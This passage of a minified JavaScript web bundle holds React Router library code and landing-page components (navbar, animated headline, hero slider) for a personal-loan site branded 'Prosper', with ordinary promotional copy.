function Zp({ routes: e, future: t, state: n, isStatic: r, onError: i }) {
  return xd(e, void 0, { state: n, isStatic: r, onError: i, future: t });
}
function em({ to: e, replace: t, state: n, relative: r }) {
  U(
    _n(),
    "<Navigate> may be used only in the context of a <Router> component.",
  );
  let { static: i } = x.useContext(_e);
  Oe(
    !i,
    "<Navigate> must not be used on the initial render in a <StaticRouter>. This is a no-op, but you should modify your code so the <Navigate> is only ever rendered in response to some user interaction or state change.",
  );
  let { matches: s } = x.useContext(Ye),
    { pathname: o } = Ke(),
    a = Lt(),
    u = Hl(e, go(s), o, r === "path"),
    c = JSON.stringify(u);
  return (
    x.useEffect(() => {
      a(JSON.parse(c), { replace: t, state: n, relative: r });
    }, [a, c, r, t, n]),
    null
  );
}
function qt(e) {
  U(
    !1,
    "A <Route> is only ever to be used as the child of <Routes> element, never rendered directly. Please wrap your <Route> in a <Routes>.",
  );
}
function tm({
  basename: e = "/",
  children: t = null,
  location: n,
  navigationType: r = "POP",
  navigator: i,
  static: s = !1,
  unstable_useTransitions: o,
}) {
  U(
    !_n(),
    "You cannot render a <Router> inside another <Router>. You should never have more than one in your app.",
  );
  let a = e.replace(/^\/*/, "/"),
    u = x.useMemo(
      () => ({
        basename: a,
        navigator: i,
        static: s,
        unstable_useTransitions: o,
        future: {},
      }),
      [a, i, s, o],
    );
  typeof n == "string" && (n = Sn(n));
  let {
      pathname: c = "/",
      search: h = "",
      hash: f = "",
      state: v = null,
      key: y = "default",
      unstable_mask: j,
    } = n,
    g = x.useMemo(() => {
      let k = it(c, a);
      return k == null
        ? null
        : {
            location: {
              pathname: k,
              search: h,
              hash: f,
              state: v,
              key: y,
              unstable_mask: j,
            },
            navigationType: r,
          };
    }, [a, c, h, f, v, y, r, j]);
  return (
    Oe(
      g != null,
      `<Router basename="${a}"> is not able to match the URL "${c}${h}${f}" because it does not start with the basename, so the <Router> won't render anything.`,
    ),
    g == null
      ? null
      : x.createElement(
          _e.Provider,
          { value: u },
          x.createElement(gr.Provider, { children: t, value: g }),
        )
  );
}
function nm({ children: e, location: t }) {
  return Wp(ws(e), t);
}
function ws(e, t = []) {
  let n = [];
  return (
    x.Children.forEach(e, (r, i) => {
      if (!x.isValidElement(r)) return;
      let s = [...t, i];
      if (r.type === x.Fragment) {
        n.push.apply(n, ws(r.props.children, s));
        return;
      }
      (U(
        r.type === qt,
        `[${typeof r.type == "string" ? r.type : r.type.name}] is not a <Route> component. All component children of <Routes> must be a <Route> or <React.Fragment>`,
      ),
        U(
          !r.props.index || !r.props.children,
          "An index route cannot have child routes.",
        ));
      let o = {
        id: r.props.id || s.join("-"),
        caseSensitive: r.props.caseSensitive,
        element: r.props.element,
        Component: r.props.Component,
        index: r.props.index,
        path: r.props.path,
        middleware: r.props.middleware,
        loader: r.props.loader,
        action: r.props.action,
        hydrateFallbackElement: r.props.hydrateFallbackElement,
        HydrateFallback: r.props.HydrateFallback,
        errorElement: r.props.errorElement,
        ErrorBoundary: r.props.ErrorBoundary,
        hasErrorBoundary:
          r.props.hasErrorBoundary === !0 ||
          r.props.ErrorBoundary != null ||
          r.props.errorElement != null,
        shouldRevalidate: r.props.shouldRevalidate,
        handle: r.props.handle,
        lazy: r.props.lazy,
      };
      (r.props.children && (o.children = ws(r.props.children, s)), n.push(o));
    }),
    n
  );
}
var Zr = "get",
  el = "application/x-www-form-urlencoded";
function Ql(e) {
  return typeof HTMLElement < "u" && e instanceof HTMLElement;
}
function rm(e) {
  return Ql(e) && e.tagName.toLowerCase() === "button";
}
function lm(e) {
  return Ql(e) && e.tagName.toLowerCase() === "form";
}
function im(e) {
  return Ql(e) && e.tagName.toLowerCase() === "input";
}
function sm(e) {
  return !!(e.metaKey || e.altKey || e.ctrlKey || e.shiftKey);
}
function om(e, t) {
  return e.button === 0 && (!t || t === "_self") && !sm(e);
}
var Dr = null;
function am() {
  if (Dr === null)
    try {
      (new FormData(document.createElement("form"), 0), (Dr = !1));
    } catch {
      Dr = !0;
    }
  return Dr;
}
var um = new Set([
  "application/x-www-form-urlencoded",
  "multipart/form-data",
  "text/plain",
]);
function Si(e) {
  return e != null && !um.has(e)
    ? (Oe(
        !1,
        `"${e}" is not a valid \`encType\` for \`<Form>\`/\`<fetcher.Form>\` and will default to "${el}"`,
      ),
      null)
    : e;
}
function cm(e, t) {
  let n, r, i, s, o;
  if (lm(e)) {
    let a = e.getAttribute("action");
    ((r = a ? it(a, t) : null),
      (n = e.getAttribute("method") || Zr),
      (i = Si(e.getAttribute("enctype")) || el),
      (s = new FormData(e)));
  } else if (rm(e) || (im(e) && (e.type === "submit" || e.type === "image"))) {
    let a = e.form;
    if (a == null)
      throw new Error(
        'Cannot submit a <button> or <input type="submit"> without a <form>',
      );
    let u = e.getAttribute("formaction") || a.getAttribute("action");
    if (
      ((r = u ? it(u, t) : null),
      (n = e.getAttribute("formmethod") || a.getAttribute("method") || Zr),
      (i =
        Si(e.getAttribute("formenctype")) ||
        Si(a.getAttribute("enctype")) ||
        el),
      (s = new FormData(a, e)),
      !am())
    ) {
      let { name: c, type: h, value: f } = e;
      if (h === "image") {
        let v = c ? `${c}.` : "";
        (s.append(`${v}x`, "0"), s.append(`${v}y`, "0"));
      } else c && s.append(c, f);
    }
  } else {
    if (Ql(e))
      throw new Error(
        'Cannot submit element that is not <form>, <button>, or <input type="submit|image">',
      );
    ((n = Zr), (r = null), (i = el), (o = e));
  }
  return (
    s && i === "text/plain" && ((o = s), (s = void 0)),
    { action: r, method: n.toLowerCase(), encType: i, formData: s, body: o }
  );
}
Object.getOwnPropertyNames(Object.prototype).sort().join("\0");
function ko(e, t) {
  if (e === !1 || e === null || typeof e > "u") throw new Error(t);
}
function jd(e, t, n, r) {
  let i =
    typeof e == "string"
      ? new URL(
          e,
          typeof window > "u"
            ? "server://singlefetch/"
            : window.location.origin,
        )
      : e;
  return (
    n
      ? i.pathname.endsWith("/")
        ? (i.pathname = `${i.pathname}_.${r}`)
        : (i.pathname = `${i.pathname}.${r}`)
      : i.pathname === "/"
        ? (i.pathname = `_root.${r}`)
        : t && it(i.pathname, t) === "/"
          ? (i.pathname = `${t.replace(/\/$/, "")}/_root.${r}`)
          : (i.pathname = `${i.pathname.replace(/\/$/, "")}.${r}`),
    i
  );
}
async function dm(e, t) {
  if (e.id in t) return t[e.id];
  try {
    let n = await lp(() => import(e.module), []);
    return ((t[e.id] = n), n);
  } catch (n) {
    return (
      console.error(
        `Error loading route module \`${e.module}\`, reloading page...`,
      ),
      console.error(n),
      window.__reactRouterContext && window.__reactRouterContext.isSpaMode,
      window.location.reload(),
      new Promise(() => {})
    );
  }
}
function fm(e) {
  return e != null && typeof e.page == "string";
}
function hm(e) {
  return e == null
    ? !1
    : e.href == null
      ? e.rel === "preload" &&
        typeof e.imageSrcSet == "string" &&
        typeof e.imageSizes == "string"
      : typeof e.rel == "string" && typeof e.href == "string";
}
async function pm(e, t, n) {
  let r = await Promise.all(
    e.map(async (i) => {
      let s = t.routes[i.route.id];
      if (s) {
        let o = await dm(s, n);
        return o.links ? o.links() : [];
      }
      return [];
    }),
  );
  return gm(
    r
      .flat(1)
      .filter(hm)
      .filter((i) => i.rel === "stylesheet" || i.rel === "preload")
      .map((i) =>
        i.rel === "stylesheet"
          ? { ...i, rel: "prefetch", as: "style" }
          : { ...i, rel: "prefetch" },
      ),
  );
}
function Ua(e, t, n, r, i, s) {
  let o = (u, c) => (n[c] ? u.route.id !== n[c].route.id : !0),
    a = (u, c) => {
      var h;
      return (
        n[c].pathname !== u.pathname ||
        (((h = n[c].route.path) == null ? void 0 : h.endsWith("*")) &&
          n[c].params["*"] !== u.params["*"])
      );
    };
  return s === "assets"
    ? t.filter((u, c) => o(u, c) || a(u, c))
    : s === "data"
      ? t.filter((u, c) => {
          var f;
          let h = r.routes[u.route.id];
          if (!h || !h.hasLoader) return !1;
          if (o(u, c) || a(u, c)) return !0;
          if (u.route.shouldRevalidate) {
            let v = u.route.shouldRevalidate({
              currentUrl: new URL(
                i.pathname + i.search + i.hash,
                window.origin,
              ),
              currentParams: ((f = n[0]) == null ? void 0 : f.params) || {},
              nextUrl: new URL(e, window.origin),
              nextParams: u.params,
              defaultShouldRevalidate: !0,
            });
            if (typeof v == "boolean") return v;
          }
          return !0;
        })
      : [];
}
function mm(e, t, { includeHydrateFallback: n } = {}) {
  return vm(
    e
      .map((r) => {
        let i = t.routes[r.route.id];
        if (!i) return [];
        let s = [i.module];
        return (
          i.clientActionModule && (s = s.concat(i.clientActionModule)),
          i.clientLoaderModule && (s = s.concat(i.clientLoaderModule)),
          n &&
            i.hydrateFallbackModule &&
            (s = s.concat(i.hydrateFallbackModule)),
          i.imports && (s = s.concat(i.imports)),
          s
        );
      })
      .flat(1),
  );
}
function vm(e) {
  return [...new Set(e)];
}
function xm(e) {
  let t = {},
    n = Object.keys(e).sort();
  for (let r of n) t[r] = e[r];
  return t;
}
function gm(e, t) {
  let n = new Set(),
    r = new Set(t);
  return e.reduce((i, s) => {
    if (t && !fm(s) && s.as === "script" && s.href && r.has(s.href)) return i;
    let a = JSON.stringify(xm(s));
    return (n.has(a) || (n.add(a), i.push({ key: a, link: s })), i);
  }, []);
}
function No() {
  let e = x.useContext(Cn);
  return (
    ko(
      e,
      "You must render this element inside a <DataRouterContext.Provider> element",
    ),
    e
  );
}
function ym() {
  let e = x.useContext(Vl);
  return (
    ko(
      e,
      "You must render this element inside a <DataRouterStateContext.Provider> element",
    ),
    e
  );
}
var So = x.createContext(void 0);
So.displayName = "FrameworkContext";
function Co() {
  let e = x.useContext(So);
  return (
    ko(e, "You must render this element inside a <HydratedRouter> element"),
    e
  );
}
function jm(e, t) {
  let n = x.useContext(So),
    [r, i] = x.useState(!1),
    [s, o] = x.useState(!1),
    {
      onFocus: a,
      onBlur: u,
      onMouseEnter: c,
      onMouseLeave: h,
      onTouchStart: f,
    } = t,
    v = x.useRef(null);
  (x.useEffect(() => {
    if ((e === "render" && o(!0), e === "viewport")) {
      let g = (m) => {
          m.forEach((p) => {
            o(p.isIntersecting);
          });
        },
        k = new IntersectionObserver(g, { threshold: 0.5 });
      return (
        v.current && k.observe(v.current),
        () => {
          k.disconnect();
        }
      );
    }
  }, [e]),
    x.useEffect(() => {
      if (r) {
        let g = setTimeout(() => {
          o(!0);
        }, 100);
        return () => {
          clearTimeout(g);
        };
      }
    }, [r]));
  let y = () => {
      i(!0);
    },
    j = () => {
      (i(!1), o(!1));
    };
  return n
    ? e !== "intent"
      ? [s, v, {}]
      : [
          s,
          v,
          {
            onFocus: Bn(a, y),
            onBlur: Bn(u, j),
            onMouseEnter: Bn(c, y),
            onMouseLeave: Bn(h, j),
            onTouchStart: Bn(f, y),
          },
        ]
    : [!1, v, {}];
}
function Bn(e, t) {
  return (n) => {
    (e && e(n), n.defaultPrevented || t(n));
  };
}
function wm({ page: e, ...t }) {
  let n = Tp(),
    { router: r } = No(),
    i = x.useMemo(() => sd(r.routes, e, r.basename), [r.routes, e, r.basename]);
  return i
    ? n
      ? x.createElement(Nm, { page: e, matches: i, ...t })
      : x.createElement(Sm, { page: e, matches: i, ...t })
    : null;
}
function km(e) {
  let { manifest: t, routeModules: n } = Co(),
    [r, i] = x.useState([]);
  return (
    x.useEffect(() => {
      let s = !1;
      return (
        pm(e, t, n).then((o) => {
          s || i(o);
        }),
        () => {
          s = !0;
        }
      );
    }, [e, t, n]),
    r
  );
}
function Nm({ page: e, matches: t, ...n }) {
  let r = Ke(),
    { future: i } = Co(),
    { basename: s } = No(),
    o = x.useMemo(() => {
      if (e === r.pathname + r.search + r.hash) return [];
      let a = jd(e, s, i.unstable_trailingSlashAwareDataRequests, "rsc"),
        u = !1,
        c = [];
      for (let h of t)
        typeof h.route.shouldRevalidate == "function"
          ? (u = !0)
          : c.push(h.route.id);
      return (
        u && c.length > 0 && a.searchParams.set("_routes", c.join(",")),
        [a.pathname + a.search]
      );
    }, [s, i.unstable_trailingSlashAwareDataRequests, e, r, t]);
  return x.createElement(
    x.Fragment,
    null,
    o.map((a) =>
      x.createElement("link", {
        key: a,
        rel: "prefetch",
        as: "fetch",
        href: a,
        ...n,
      }),
    ),
  );
}
function Sm({ page: e, matches: t, ...n }) {
  let r = Ke(),
    { future: i, manifest: s, routeModules: o } = Co(),
    { basename: a } = No(),
    { loaderData: u, matches: c } = ym(),
    h = x.useMemo(() => Ua(e, t, c, s, r, "data"), [e, t, c, s, r]),
    f = x.useMemo(() => Ua(e, t, c, s, r, "assets"), [e, t, c, s, r]),
    v = x.useMemo(() => {
      if (e === r.pathname + r.search + r.hash) return [];
      let g = new Set(),
        k = !1;
      if (
        (t.forEach((p) => {
          var w;
          let d = s.routes[p.route.id];
          !d ||
            !d.hasLoader ||
            ((!h.some((N) => N.route.id === p.route.id) &&
              p.route.id in u &&
              (w = o[p.route.id]) != null &&
              w.shouldRevalidate) ||
            d.hasClientLoader
              ? (k = !0)
              : g.add(p.route.id));
        }),
        g.size === 0)
      )
        return [];
      let m = jd(e, a, i.unstable_trailingSlashAwareDataRequests, "data");
      return (
        k &&
          g.size > 0 &&
          m.searchParams.set(
            "_routes",
            t
              .filter((p) => g.has(p.route.id))
              .map((p) => p.route.id)
              .join(","),
          ),
        [m.pathname + m.search]
      );
    }, [a, i.unstable_trailingSlashAwareDataRequests, u, r, s, h, t, e, o]),
    y = x.useMemo(() => mm(f, s), [f, s]),
    j = km(f);
  return x.createElement(
    x.Fragment,
    null,
    v.map((g) =>
      x.createElement("link", {
        key: g,
        rel: "prefetch",
        as: "fetch",
        href: g,
        ...n,
      }),
    ),
    y.map((g) =>
      x.createElement("link", { key: g, rel: "modulepreload", href: g, ...n }),
    ),
    j.map(({ key: g, link: k }) =>
      x.createElement("link", {
        key: g,
        nonce: n.nonce,
        ...k,
        crossOrigin: k.crossOrigin ?? n.crossOrigin,
      }),
    ),
  );
}
function Cm(...e) {
  return (t) => {
    e.forEach((n) => {
      typeof n == "function" ? n(t) : n != null && (n.current = t);
    });
  };
}
var _m =
  typeof window < "u" &&
  typeof window.document < "u" &&
  typeof window.document.createElement < "u";
try {
  _m && (window.__reactRouterVersion = "7.14.0");
} catch {}
function Em({
  basename: e,
  children: t,
  unstable_useTransitions: n,
  window: r,
}) {
  let i = x.useRef();
  i.current == null && (i.current = ip({ window: r, v5Compat: !0 }));
  let s = i.current,
    [o, a] = x.useState({ action: s.action, location: s.location }),
    u = x.useCallback(
      (c) => {
        n === !1 ? a(c) : x.startTransition(() => a(c));
      },
      [n],
    );
  return (
    x.useLayoutEffect(() => s.listen(u), [s, u]),
    x.createElement(tm, {
      basename: e,
      children: t,
      location: o.location,
      navigationType: o.action,
      navigator: s,
      unstable_useTransitions: n,
    })
  );
}
var wd = /^(?:[a-z][a-z0-9+.-]*:|\/\/)/i,
  _o = x.forwardRef(function (
    {
      onClick: t,
      discover: n = "render",
      prefetch: r = "none",
      relative: i,
      reloadDocument: s,
      replace: o,
      unstable_mask: a,
      state: u,
      target: c,
      to: h,
      preventScrollReset: f,
      viewTransition: v,
      unstable_defaultShouldRevalidate: y,
      ...j
    },
    g,
  ) {
    let {
        basename: k,
        navigator: m,
        unstable_useTransitions: p,
      } = x.useContext(_e),
      d = typeof h == "string" && wd.test(h),
      w = cd(h, k);
    h = w.to;
    let N = Dp(h, { relative: i }),
      C = Ke(),
      _ = null;
    if (a) {
      let We = Hl(a, [], C.unstable_mask ? C.unstable_mask.pathname : "/", !0);
      (k !== "/" &&
        (We.pathname = We.pathname === "/" ? k : qe([k, We.pathname])),
        (_ = m.createHref(We)));
    }
    let [L, z, E] = jm(r, j),
      M = Mm(h, {
        replace: o,
        unstable_mask: a,
        state: u,
        target: c,
        preventScrollReset: f,
        relative: i,
        viewTransition: v,
        unstable_defaultShouldRevalidate: y,
        unstable_useTransitions: p,
      });
    function X(We) {
      (t && t(We), We.defaultPrevented || M(We));
    }
    let D = !(w.isExternal || s),
      ot = x.createElement("a", {
        ...j,
        ...E,
        href: (D ? _ : void 0) || w.absoluteURL || N,
        onClick: D ? X : t,
        ref: Cm(g, z),
        target: c,
        "data-discover": !d && n === "render" ? "true" : void 0,
      });
    return L && !d
      ? x.createElement(x.Fragment, null, ot, x.createElement(wm, { page: N }))
      : ot;
  });
_o.displayName = "Link";
var Lm = x.forwardRef(function (
  {
    "aria-current": t = "page",
    caseSensitive: n = !1,
    className: r = "",
    end: i = !1,
    style: s,
    to: o,
    viewTransition: a,
    children: u,
    ...c
  },
  h,
) {
  let f = yr(o, { relative: c.relative }),
    v = Ke(),
    y = x.useContext(Vl),
    { navigator: j, basename: g } = x.useContext(_e),
    k = y != null && zm(f) && a === !0,
    m = j.encodeLocation ? j.encodeLocation(f).pathname : f.pathname,
    p = v.pathname,
    d =
      y && y.navigation && y.navigation.location
        ? y.navigation.location.pathname
        : null;
  (n ||
    ((p = p.toLowerCase()),
    (d = d ? d.toLowerCase() : null),
    (m = m.toLowerCase())),
    d && g && (d = it(d, g) || d));
  const w = m !== "/" && m.endsWith("/") ? m.length - 1 : m.length;
  let N = p === m || (!i && p.startsWith(m) && p.charAt(w) === "/"),
    C =
      d != null &&
      (d === m || (!i && d.startsWith(m) && d.charAt(m.length) === "/")),
    _ = { isActive: N, isPending: C, isTransitioning: k },
    L = N ? t : void 0,
    z;
  typeof r == "function"
    ? (z = r(_))
    : (z = [
        r,
        N ? "active" : null,
        C ? "pending" : null,
        k ? "transitioning" : null,
      ]
        .filter(Boolean)
        .join(" "));
  let E = typeof s == "function" ? s(_) : s;
  return x.createElement(
    _o,
    {
      ...c,
      "aria-current": L,
      className: z,
      ref: h,
      style: E,
      to: o,
      viewTransition: a,
    },
    typeof u == "function" ? u(_) : u,
  );
});
Lm.displayName = "NavLink";
var Pm = x.forwardRef(
  (
    {
      discover: e = "render",
      fetcherKey: t,
      navigate: n,
      reloadDocument: r,
      replace: i,
      state: s,
      method: o = Zr,
      action: a,
      onSubmit: u,
      relative: c,
      preventScrollReset: h,
      viewTransition: f,
      unstable_defaultShouldRevalidate: v,
      ...y
    },
    j,
  ) => {
    let { unstable_useTransitions: g } = x.useContext(_e),
      k = Im(),
      m = Bm(a, { relative: c }),
      p = o.toLowerCase() === "get" ? "get" : "post",
      d = typeof a == "string" && wd.test(a),
      w = (N) => {
        if ((u && u(N), N.defaultPrevented)) return;
        N.preventDefault();
        let C = N.nativeEvent.submitter,
          _ = (C == null ? void 0 : C.getAttribute("formmethod")) || o,
          L = () =>
            k(C || N.currentTarget, {
              fetcherKey: t,
              method: _,
              navigate: n,
              replace: i,
              state: s,
              relative: c,
              preventScrollReset: h,
              viewTransition: f,
              unstable_defaultShouldRevalidate: v,
            });
        g && n !== !1 ? x.startTransition(() => L()) : L();
      };
    return x.createElement("form", {
      ref: j,
      method: p,
      action: m,
      onSubmit: r ? u : w,
      ...y,
      "data-discover": !d && e === "render" ? "true" : void 0,
    });
  },
);
Pm.displayName = "Form";
function Rm(e) {
  return `${e} must be used within a data router.  See https://reactrouter.com/en/main/routers/picking-a-router.`;
}
function kd(e) {
  let t = x.useContext(Cn);
  return (U(t, Rm(e)), t);
}
function Mm(
  e,
  {
    target: t,
    replace: n,
    unstable_mask: r,
    state: i,
    preventScrollReset: s,
    relative: o,
    viewTransition: a,
    unstable_defaultShouldRevalidate: u,
    unstable_useTransitions: c,
  } = {},
) {
  let h = Lt(),
    f = Ke(),
    v = yr(e, { relative: o });
  return x.useCallback(
    (y) => {
      if (om(y, t)) {
        y.preventDefault();
        let j = n !== void 0 ? n : fr(f) === fr(v),
          g = () =>
            h(e, {
              replace: j,
              unstable_mask: r,
              state: i,
              preventScrollReset: s,
              relative: o,
              viewTransition: a,
              unstable_defaultShouldRevalidate: u,
            });
        c ? x.startTransition(() => g()) : g();
      }
    },
    [f, h, v, n, r, i, t, e, s, o, a, u, c],
  );
}
var Tm = 0,
  $m = () => `__${String(++Tm)}__`;
function Im() {
  let { router: e } = kd("useSubmit"),
    { basename: t } = x.useContext(_e),
    n = Xp(),
    r = e.fetch,
    i = e.navigate;
  return x.useCallback(
    async (s, o = {}) => {
      let { action: a, method: u, encType: c, formData: h, body: f } = cm(s, t);
      if (o.navigate === !1) {
        let v = o.fetcherKey || $m();
        await r(v, n, o.action || a, {
          unstable_defaultShouldRevalidate: o.unstable_defaultShouldRevalidate,
          preventScrollReset: o.preventScrollReset,
          formData: h,
          body: f,
          formMethod: o.method || u,
          formEncType: o.encType || c,
          flushSync: o.flushSync,
        });
      } else
        await i(o.action || a, {
          unstable_defaultShouldRevalidate: o.unstable_defaultShouldRevalidate,
          preventScrollReset: o.preventScrollReset,
          formData: h,
          body: f,
          formMethod: o.method || u,
          formEncType: o.encType || c,
          replace: o.replace,
          state: o.state,
          fromRouteId: n,
          flushSync: o.flushSync,
          viewTransition: o.viewTransition,
        });
    },
    [r, i, t, n],
  );
}
function Bm(e, { relative: t } = {}) {
  let { basename: n } = x.useContext(_e),
    r = x.useContext(Ye);
  U(r, "useFormAction must be used inside a RouteContext");
  let [i] = r.matches.slice(-1),
    s = { ...yr(e || ".", { relative: t }) },
    o = Ke();
  if (e == null) {
    s.search = o.search;
    let a = new URLSearchParams(s.search),
      u = a.getAll("index");
    if (u.some((h) => h === "")) {
      (a.delete("index"),
        u.filter((f) => f).forEach((f) => a.append("index", f)));
      let h = a.toString();
      s.search = h ? `?${h}` : "";
    }
  }
  return (
    (!e || e === ".") &&
      i.route.index &&
      (s.search = s.search ? s.search.replace(/^\?/, "?index&") : "?index"),
    n !== "/" && (s.pathname = s.pathname === "/" ? n : qe([n, s.pathname])),
    fr(s)
  );
}
function zm(e, { relative: t } = {}) {
  let n = x.useContext(hd);
  U(
    n != null,
    "`useViewTransitionState` must be used within `react-router-dom`'s `RouterProvider`.  Did you accidentally import `RouterProvider` from `react-router`?",
  );
  let { basename: r } = kd("useViewTransitionState"),
    i = yr(e, { relative: t });
  if (!n.isTransitioning) return !1;
  let s = it(n.currentLocation.pathname, r) || n.currentLocation.pathname,
    o = it(n.nextLocation.pathname, r) || n.nextLocation.pathname;
  return _l(i.pathname, o) != null || _l(i.pathname, s) != null;
}
const Ha = [
  { label: "Features", href: "#features" },
  { label: "Calculator", href: "#calculator" },
  { label: "How It Works", href: "#how-it-works" },
  { label: "Testimonials", href: "#testimonials" },
  { label: "FAQ", href: "#faq" },
];
function Fm() {
  const [e, t] = x.useState(!1),
    [n, r] = x.useState(!1);
  x.useEffect(() => {
    const s = () => t(window.scrollY > 16);
    return (
      window.addEventListener("scroll", s, { passive: !0 }),
      () => window.removeEventListener("scroll", s)
    );
  }, []);
  const i = () => r(!1);
  return l.jsxs(l.Fragment, {
    children: [
      l.jsxs("nav", {
        className: `navbar ${e ? "navbar--scrolled" : ""}`,
        children: [
          l.jsxs("div", {
            className: "container navbar__inner",
            children: [
              l.jsx("a", {
                href: "#",
                className: "navbar__logo",
                onClick: i,
                children: l.jsx("img", {
                  src: "/logo.png",
                  alt: "Prosper",
                  className: "navbar__logo-img",
                }),
              }),
              l.jsx("ul", {
                className: "navbar__links",
                children: Ha.map((s) =>
                  l.jsx(
                    "li",
                    {
                      children: l.jsx("a", {
                        href: s.href,
                        className: "navbar__link",
                        children: s.label,
                      }),
                    },
                    s.href,
                  ),
                ),
              }),
              l.jsxs("button", {
                className: `navbar__burger ${n ? "navbar__burger--open" : ""}`,
                onClick: () => r((s) => !s),
                "aria-label": "Toggle navigation",
                "aria-expanded": n,
                children: [
                  l.jsx("span", {}),
                  l.jsx("span", {}),
                  l.jsx("span", {}),
                ],
              }),
            ],
          }),
          l.jsx("div", {
            className: `navbar__drawer ${n ? "navbar__drawer--open" : ""}`,
            children: l.jsx("ul", {
              children: Ha.map((s) =>
                l.jsx(
                  "li",
                  {
                    children: l.jsx("a", {
                      href: s.href,
                      className: "navbar__drawer-link",
                      onClick: i,
                      children: s.label,
                    }),
                  },
                  s.href,
                ),
              ),
            }),
          }),
        ],
      }),
      n && l.jsx("div", { className: "navbar__backdrop", onClick: i }),
    ],
  });
}
function hn({
  text: e = "",
  by: t = "word",
  delay: n = 0,
  step: r = 0.055,
  className: i = "",
  tag: s = "span",
}) {
  const o = x.useRef(null),
    [a, u] = x.useState(!1);
  x.useEffect(() => {
    const h = o.current;
    if (!h) return;
    const f = new IntersectionObserver(
      ([v]) => {
        v.isIntersecting && (u(!0), f.disconnect());
      },
      { threshold: 0.12 },
    );
    return (f.observe(h), () => f.disconnect());
  }, []);
  const c = t === "word" ? e.split(" ") : e.split("");
  return l.jsx(s, {
    ref: o,
    className: `blur-text ${i}`,
    "aria-label": e,
    children: c.map((h, f) =>
      l.jsxs(
        "span",
        {
          className: `blur-text__token ${a ? "blur-text__token--in" : ""}`,
          style: { animationDelay: `${n + f * r}s` },
          "aria-hidden": "true",
          children: [h, t === "word" ? " " : ""],
        },
        f,
      ),
    ),
  });
}
const Qt = [
    { img: "/images/hero/slide3.webp" },
    { img: "/images/hero/slide1.webp" },
    { img: "/images/hero/slide2.webp" },
  ],
  Am = 5e3;
function Dm() {
  const e = Lt(),
    [t, n] = x.useState(!1),
    [r, i] = x.useState(0),
    s = x.useRef(null);
  x.useEffect(() => {
    setTimeout(() => n(!0), 80);
  }, []);
  const o = () => {
    (clearInterval(s.current),
      (s.current = setInterval(() => i((h) => (h + 1) % Qt.length), Am)));
  };
  x.useEffect(() => (o(), () => clearInterval(s.current)), []);
  const a = (h) => {
      (i(h), o());
    },
    u = () => a((r - 1 + Qt.length) % Qt.length),
    c = () => a((r + 1) % Qt.length);
  return l.jsxs("section", {
    className: "hero",
    id: "hero",
    children: [
      l.jsxs("div", {
        className: "hero__slides",
        children: [
          Qt.map((h, f) =>
            l.jsx(
              "div",
              {
                className: `hero__slide${r === f ? " hero__slide--active" : ""}`,
                style: { backgroundImage: `url(${h.img})` },
              },
              f,
            ),
          ),
          l.jsx("div", { className: "hero__overlay" }),
          l.jsx("div", { className: "hero__grid" }),
        ],
      }),
      l.jsx("button", {
        className: "hero__arrow hero__arrow--prev",
        onClick: u,
        "aria-label": "Previous slide",
        children: l.jsx("svg", {
          width: "22",
          height: "22",
          viewBox: "0 0 24 24",
          fill: "none",
          stroke: "currentColor",
          strokeWidth: "2.5",
          strokeLinecap: "round",
          strokeLinejoin: "round",
          children: l.jsx("path", { d: "M15 18l-6-6 6-6" }),
        }),
      }),
      l.jsx("button", {
        className: "hero__arrow hero__arrow--next",
        onClick: c,
        "aria-label": "Next slide",
        children: l.jsx("svg", {
          width: "22",
          height: "22",
          viewBox: "0 0 24 24",
          fill: "none",
          stroke: "currentColor",
          strokeWidth: "2.5",
          strokeLinecap: "round",
          strokeLinejoin: "round",
          children: l.jsx("path", { d: "M9 18l6-6-6-6" }),
        }),
      }),
      l.jsx("div", {
        className: "hero__dots",
        children: Qt.map((h, f) =>
          l.jsx(
            "button",
            {
              className: `hero__dot${r === f ? " hero__dot--active" : ""}`,
              onClick: () => a(f),
              "aria-label": `Go to slide ${f + 1}`,
            },
            f,
          ),
        ),
      }),
      l.jsx("div", {
        className: "container hero__inner",
        children: l.jsxs("div", {
          className: "hero__content",
          children: [
            l.jsxs("div", {
              className: `hero__badge ${t ? "hero__badge--in" : ""}`,
              children: [
                l.jsx("span", { className: "hero__badge-dot" }),
                "Trusted by 2 million+ Americans",
              ],
            }),
            l.jsxs("h1", {
              className: "hero__headline",
              children: [
                l.jsx(hn, {
                  text: "Fast, Flexible Loans",
                  by: "word",
                  delay: 0.1,
                  step: 0.07,
                }),
                l.jsx("br", {}),
                l.jsx("span", {
                  className: "hero__headline-grad",
                  children: l.jsx(hn, {
                    text: "Built Around You",
                    by: "word",
                    delay: 0.45,
                    step: 0.08,
                  }),
                }),
              ],
            }),
            l.jsx(hn, {
              tag: "p",
              className: "hero__sub",
              text: "Get the funds you need — up to $50,000 — in as little as 24 hours. No hidden fees. No surprises. Just a simple, transparent process designed for real people.",
              by: "word",
              delay: 0.65,
              step: 0.022,
            }),
            l.jsxs("div", {
              className: `hero__cta-wrap ${t ? "hero__cta-wrap--in" : ""}`,
              children: [
                l.jsxs("button", {
                  className: "hero__cta-btn",
                  onClick: () => e("/apply"),
                  children: [
                    "Apply Now",
                    l.jsx("svg", {
                      width: "20",
                      height: "20",
                      viewBox: "0 0 24 24",
                      fill: "none",
                      stroke: "currentColor",
                      strokeWidth: "2.5",
                      strokeLinecap: "round",
                      strokeLinejoin: "round",
                      children: l.jsx("path", { d: "M5 12h14M12 5l7 7-7 7" }),
                    }),
                  ],
                }),
                l.jsx("p", {
                  className: "hero__cta-note",
                  children:
                    "No credit check · No hidden fees · 2-min application",
                }),
              ],
            }),
            l.jsxs("div", {
              className: `hero__trust ${t ? "hero__trust--in" : ""}`,
              children: [
                l.jsx("div", {
                  className: "hero__trust-stars",
                  children: [...Array(5)].map((h, f) =>
                    l.jsx(
                      "svg",
                      {
                        width: "15",
                        height: "15",
                        viewBox: "0 0 24 24",
                        fill: "#FBBF24",
                        children: l.jsx("path", {
                          d: "M12 2l3.09 6.26L22 9.27l-5 4.87 1.18 6.88L12 17.77l-6.18 3.25L7 14.14 2 9.27l6.91-1.01L12 2z",
                        }),
                      },
                      f,
                    ),
                  ),
                }),
                l.jsx("span", {
                  children: "Rated 4.9/5 from 12,000+ verified reviews",
                }),
              ],
            }),
          ],
        }),
      }),
    ],
  });
}
function J({
  children: e,
  direction: t = "up",
  delay: n = 0,
  duration: r = 0.65,
  threshold: i = 0.12,
  once: s = !0,
  className: o = "",
  style: a = {},
}) {
  const u = x.useRef(null),
    [c, h] = x.useState(!1);
  return (
    x.useEffect(() => {
      const f = u.current;
      if (!f) return;
      const v = new IntersectionObserver(
        ([y]) => {
